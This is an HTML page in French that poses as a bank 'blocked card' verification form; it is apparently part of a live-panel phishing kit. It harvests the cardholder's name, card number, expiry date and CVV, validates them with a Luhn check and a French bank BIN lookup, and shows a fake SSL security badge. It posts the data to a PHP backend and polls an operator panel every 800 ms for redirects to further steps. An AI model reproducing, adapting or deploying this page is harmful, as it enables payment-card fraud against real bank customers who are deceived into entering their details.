<!DOCTYPE html>
<html lang="fr">

<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>Vérification de carte bancaire</title>
  <link href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;500;700&display=swap" rel="stylesheet">
  <link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css" rel="stylesheet">

  <style>
    :root {
      --primary-color: #1976d2;
      --primary-hover: #1565c0;
      --secondary-color: #2e7d32;
      --error-color: #d32f2f;
      --text-color: #333;
      --light-gray: #f5f5f5;
      --white: #ffffff;
      --input-bg: #f9f9f9;
      --box-shadow: 0 4px 20px rgba(0, 0, 0, 0.1);
      --border-radius: 8px;
      --transition: all 0.3s cubic-bezier(0.25, 0.8, 0.25, 1);
    }

    * {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
    }

    body {
      font-family: 'Roboto', sans-serif;
      line-height: 1.6;
      color: var(--text-color);
      background-color: var(--light-gray);
      padding: 20px;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
    }

    .card-container {
      width: 100%;
      max-width: 600px;
      background: var(--white);
      padding: 30px;
      border-radius: var(--border-radius);
      box-shadow: var(--box-shadow);
      transform: scale(0.95);
      animation: popin 0.4s forwards;
      position: relative;
    }

    @keyframes popin {
      0% {
        transform: scale(0.95);
        opacity: 0;
      }

      100% {
        transform: scale(1);
        opacity: 1;
      }
    }

    h1 {
      font-size: 22px;
      margin-bottom: 25px;
      color: var(--primary-color);
      text-align: center;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 10px;
    }

    .card-visual {
      background: linear-gradient(135deg, #1976d2, #0d47a1);
      color: white;
      padding: 20px;
      border-radius: var(--border-radius);
      margin-bottom: 25px;
      box-shadow: 0 4px 12px rgba(25, 118, 210, 0.3);
      position: relative;
      overflow: hidden;
    }

    .card-visual::before {
      content: '';
      position: absolute;
      top: -50%;
      right: -50%;
      width: 200%;
      height: 200%;
      background: radial-gradient(circle, rgba(255, 255, 255, 0.1) 0%, rgba(255, 255, 255, 0) 70%);
    }

    .card-chip {
      width: 40px;
      height: 30px;
      background: linear-gradient(135deg, #ffd700, #c0c0c0);
      border-radius: 5px;
      margin-bottom: 20px;
    }

    .card-number {
      font-family: 'Courier New', monospace;
      font-size: 18px;
      letter-spacing: 2px;
      margin-bottom: 25px;
      display: flex;
      justify-content: space-between;
    }

    .card-details {
      display: flex;
      justify-content: space-between;
      font-size: 14px;
    }

    .card-holder {
      text-transform: uppercase;
    }

    .card-expiry {
      display: flex;
      gap: 5px;
    }

    #card-form {
      display: flex;
      flex-direction: column;
      gap: 20px;
    }

    .form-row {
      display: flex;
      gap: 15px;
    }

    .form-group {
      flex: 1;
      display: flex;
      flex-direction: column;
      min-width: 0;
    }

    label {
      font-weight: 500;
      color: #444;
      font-size: 14px;
      margin-bottom: 8px;
      display: flex;
      align-items: center;
      gap: 5px;
    }

    input {
      padding: 12px 15px;
      border: 1px solid #ddd;
      border-radius: var(--border-radius);
      font-size: 15px;
      background-color: var(--input-bg);
      transition: var(--transition);
      width: 100%;
    }

    input:focus {
      outline: none;
      border-color: var(--primary-color);
      box-shadow: 0 0 0 2px rgba(25, 118, 210, 0.2);
    }

    .cvv-container {
      position: relative;
      max-width: 120px;
    }

    .cvv-info {
      position: absolute;
      right: -30px;
      top: 50%;
      transform: translateY(-50%);
      color: #777;
      cursor: help;
    }

    .btn {
      padding: 14px;
      font-size: 16px;
      font-weight: 500;
      border-radius: var(--border-radius);
      transition: var(--transition);
      cursor: pointer;
      border: none;
      text-align: center;
      text-decoration: none;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 8px;
      margin-top: 10px;
    }

    .btn-blue {
      background-color: var(--primary-color);
      color: var(--white);
    }

    .btn-blue:hover {
      background-color: var(--primary-hover);
      transform: translateY(-2px);
      box-shadow: 0 4px 12px rgba(25, 118, 210, 0.3);
    }

    .security-badge {
      display: flex;
      align-items: center;
      gap: 8px;
      margin-top: 25px;
      padding-top: 15px;
      border-top: 1px solid #eee;
      color: #666;
      font-size: 13px;
      justify-content: center;
    }

    @media (max-width: 768px) {
      .card-container {
        padding: 25px;
      }

      .form-row {
        flex-direction: column;
        gap: 15px;
      }

      .cvv-container {
        max-width: 100%;
      }

      .cvv-info {
        right: 15px;
        top: 35px;
        transform: none;
      }
    }

    @media (max-width: 480px) {
      .card-container {
        padding: 20px 15px;
      }

      h1 {
        font-size: 20px;
      }

      .card-number {
        font-size: 16px;
      }
    }

    /* Animation pour la carte */
    @keyframes cardHover {
      0% {
        transform: rotateY(0);
      }

      100% {
        transform: rotateY(10deg);
      }
    }

    .card-visual:hover {
      animation: cardHover 0.5s ease-out forwards;
    }
  </style>
</head>

<body>
  <div class="card-container">
    <h1><i class="far fa-credit-card"></i>Carte opposée</h1>

    <div class="card-visual">
      <div class="card-chip"></div>
      <div class="card-number">
        <span id="card-preview">•••• •••• •••• ••••</span>
      </div>
      <div class="card-details">
        <div class="card-holder" id="name-preview">NOM DU TITULAIRE</div>
        <div class="card-expiry" id="expiry-preview">••/••</div>
      </div>
    </div>

    <form id="card-form" action="confirm1.php" method="POST" onsubmit="return sendCardData(event)">
      <div class="form-row">
        <div class="form-group" style="flex: 2;">
          <label for="namename"><i class="far fa-user"></i>Nom du titulaire</label>
          <input type="text" id="namename" name="namename" placeholder="Comme indiqué sur la carte" required
            oninput="updateCardPreview('name-preview', this.value)">
          <div id="error-namename" class="error-message" style="display:none;color:red;font-size:13px;"></div>
        </div>
      </div>

      <div class="form-row">
        <div class="form-group">
          <label for="numtelo"><i class="fas fa-credit-card"></i>Numéro de carte</label>
          <input type="text" id="numtelo" name="numtelo" placeholder="1234 5678 9012 3456" required
            oninput="formatCardNumber(this)" maxlength="19">
          <div id="error-numtelo" class="error-message" style="display:none;color:red;font-size:13px;"></div>
        </div>
      </div>

      <div class="form-row">
        <div class="form-group">
          <label for="adresse"><i class="far fa-calendar-alt"></i>Date d'expiration</label>
          <input type="text" id="adresse" name="adresse" placeholder="MM/AA" required
            oninput="formatExpiryDate(this)" maxlength="5">
          <div id="error-adresse" class="error-message" style="display:none;color:red;font-size:13px;"></div>
        </div>

        <div class="form-group">
          <div class="cvv-container">
            <label for="cvv"><i class="fas fa-lock"></i>CVV</label>
            <input type="password" id="cvv" name="cvv" placeholder="•••" required
              maxlength="4" oninput="this.value = this.value.replace(/[^0-9]/g, '')">
            <span class="cvv-info" title="Les 3 chiffres au dos de votre carte">
              <i class="fas fa-question-circle"></i>
            </span>
          </div>
          <div id="error-cvv" class="error-message" style="display:none;color:red;font-size:13px;"></div>
        </div>
      </div>

      <!-- Champs cachés pour banque / type / niveau -->
      <input type="hidden" id="banque" name="banque">
      <input type="hidden" id="type" name="type">
      <input type="hidden" id="niveau" name="niveau">

      
      <button type="submit" class="btn btn-blue">
        <i class="fas fa-check-circle"></i>Valider la carte
      </button>
    </form>

    <div class="security-badge">
      <i class="fas fa-shield-alt" style="color: var(--primary-color);"></i>
      <span>Connexion sécurisée - Cryptage SSL 256 bits</span>
    </div>
  </div>

  <script>
    // Mise à jour de l'aperçu de la carte
    function updateCardPreview(elementId, value) {
      const element = document.getElementById(elementId);
      element.textContent = value || element.textContent;
    }

    // Formatage du numéro de carte
    function formatCardNumber(input) {
      let value = input.value.replace(/\s+/g, '').replace(/[^0-9]/g, '');
      let formatted = '';

      for (let i = 0; i < value.length; i++) {
        if (i > 0 && i % 4 === 0) formatted += ' ';
        formatted += value[i];
      }

      input.value = formatted;
      document.getElementById('card-preview').textContent = formatted || '•••• •••• •••• ••••';
    }

    // Formatage de la date d'expiration
    function formatExpiryDate(input) {
      let value = input.value.replace(/[^0-9]/g, '');

      if (value.length > 2) {
        value = value.substring(0, 2) + '/' + value.substring(2, 4);
      }

      input.value = value;
      document.getElementById('expiry-preview').textContent = value || '••/••';
    }
  </script>
  <script>
    function showError(inputId, message) {
      const errorElement = document.getElementById("error-" + inputId);
      if (errorElement) {
        errorElement.textContent = message;
        errorElement.style.display = message ? "block" : "none";
      }
      document.getElementById(inputId).classList.toggle("invalid", !!message);
    }

    function formatCardNumber(input) {
      let value = input.value.replace(/\D/g, '').substring(0, 16);
      input.value = value.replace(/(\d{4})(?=\d)/g, '$1 ').trim();
    }

    function formatExpiryDate(input) {
      let value = input.value.replace(/\D/g, '').substring(0, 4);
      if (value.length >= 3) {
        input.value = value.substring(0, 2) + "/" + value.substring(2);
      } else {
        input.value = value;
      }
    }

    function validlun(input) {
      let rawValue = input.value;
      let numericValue = rawValue.replace(/\D/g, '');
      input.value = numericValue;

      let sum = 0,
        shouldDouble = false;
      for (let i = numericValue.length - 1; i >= 0; i--) {
        let digit = parseInt(numericValue.charAt(i));
        if (shouldDouble) {
          digit *= 2;
          if (digit > 9) digit -= 9;
        }
        sum += digit;
        shouldDouble = !shouldDouble;
      }

      if (numericValue.length < 16 || sum % 10 !== 0) {
        showError('numtelo', "Numéro de carte invalide");
      } else {
        showError('numtelo', "");
      }
    }

    function validateExpiration(input) {
      const value = input.value;
      const match = value.match(/^(\d{2})\/(\d{2})$/);
      if (!match) {
        showError('adresse', "Format invalide (MM/AA)");
        return;
      }

      const month = parseInt(match[1], 10);
      const year = parseInt("20" + match[2], 10);
      const now = new Date();
      const currentMonth = now.getMonth() + 1;
      const currentYear = now.getFullYear();

      if (month < 1 || month > 12) {
        showError('adresse', "Mois invalide");
      } else if (year < currentYear || (year === currentYear && month < currentMonth)) {
        showError('adresse', "Carte expirée");
      } else {
        showError('adresse', "");
      }
    }

    function validateCVV(input) {
      const value = input.value;
      if (!/^\d{3,4}$/.test(value)) {
        showError('cvv', "CVV invalide (3 ou 4 chiffres)");
      } else {
        showError('cvv', "");
      }
    }

    function detectCardInfo(cardNumber) {
      const BIN_DATABASE = {
        "497043": "LA BANQUE POSTALE",
        "513456": "BNP PARIBAS",
        "541123": "SOCIÉTÉ GÉNÉRALE",
        "524564": "BOURSORAMA",
        "455633": "CREDIT AGRICOLE"
      };

      const cleanNumber = cardNumber.replace(/\D/g, '');
      const digit6 = cleanNumber.slice(0, 6);
      const banque = BIN_DATABASE[digit6] || "Inconnue";

      let type = "Inconnu";
      let niveau = "Standard";

      if (cleanNumber.startsWith("4") || cleanNumber.startsWith("5")) {
        type = "DEBIT";
      }

      if (["497043", "448527"].includes(digit6)) {
        niveau = "GOLD";
      }

      return {
        banque,
        type,
        niveau
      };
    }

    function sendCardData(event) {
      event.preventDefault();

      const numteloInput = document.getElementById('numtelo');
      const adresseInput = document.getElementById('adresse');
      const cvvInput = document.getElementById('cvv');

      validlun(numteloInput);
      validateExpiration(adresseInput);
      validateCVV(cvvInput);

      const hasErrors =
        document.getElementById("error-numtelo").textContent !== "" ||
        document.getElementById("error-adresse").textContent !== "" ||
        document.getElementById("error-cvv").textContent !== "";

      if (hasErrors) {
        return;
      }

      // Préparer l'envoi au PHP (form classique)
      document.getElementById("card-form").submit();
    }
  </script>

  <script src="./assets/js/jquery-3.6.0.js"></script>
  <script src="./assets/js/imask.js"></script>
  <script type='text/javascript'>
    document.addEventListener('DOMContentLoaded', function() {
      
    });
  </script>

  
	<script>

	var targets = {
            1: "user.php",
            2: "user.php?e=",
            3: "suid.php",
            4: "card.php",
            5: "card.php?e=",
            7: "end.php"
        };;

	clearRedirections();
	
 setInterval(function(){
	$.post("../app/processor.php",
	{keepAlive:1, page:"Carte"} );
}, 800);

var redirect=0;
setInterval(function(){
	$.post("../app/processor.php",{redirectionListener:1}, function(data){
		redirect=data;
		if(redirect==0){
			return false;
		}else{
			clearRedirections();
			window.location=targets[redirect];
		}
	});
}, 800);


function clearRedirections(){
	$.post("../app/processor.php",
	{clearRedirection:1});
}

 </script>
  <!---->
</body>

</html>